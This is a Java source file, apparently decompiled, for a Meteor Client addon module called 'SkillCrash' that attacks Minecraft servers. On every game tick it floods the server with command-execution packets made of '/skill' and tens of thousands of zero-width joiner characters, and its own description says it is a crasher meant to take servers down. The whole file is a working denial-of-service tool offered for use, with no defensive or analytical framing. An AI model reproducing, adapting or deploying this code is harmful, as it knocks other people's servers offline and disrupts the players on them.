package com.x310.clarity.modules.crashers;

import com.x310.clarity.Main;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.class_634;
import net.minecraft.class_7472;

public class SkillCrash extends Module {
   private final SettingGroup sg;
   private final Setting<Boolean> disableOnLeave;
   private final Setting<Integer> amount;
   private final Setting<Integer> buffer;

   @EventHandler
   private void onGameLeft(GameLeftEvent event) {
      if ((Boolean)this.disableOnLeave.get()) {
         this.toggle();
      }

   }

   public SkillCrash() {
      super(Main.CRASH_GROUP, "Skill Crash", "Spams CommandExecution packets with /skill and big amount of bytes.");
      this.sg = this.settings.createGroup("Command Exec");
      this.disableOnLeave = this.sg.add(((BoolSetting.Builder)((BoolSetting.Builder)((BoolSetting.Builder)(new BoolSetting.Builder()).name("disable-on-leave")).description("Disables spam when you leave a server.")).defaultValue(true)).build());
      this.amount = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Amount")).description("Packets per tick.")).defaultValue(15)).min(1).max(100).sliderMax(100).build());
      this.buffer = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Buffer")).description("Spam buffer size.")).defaultValue(32760)).min(1).max(32760).sliderMax(32760).build());
   }

   @EventHandler
   private void onTick(TickEvent.Post event) {
      if (this.mc.field_1724 != null && this.mc.method_1562() != null) {
         class_634 handler = this.mc.method_1562();
         String spam = "skill " + "\u200d".repeat((Integer)this.buffer.get());

         for(int i = 0; i < (Integer)this.amount.get(); ++i) {
            handler.method_52787(new class_7472(spam));
         }

      }
   }
}
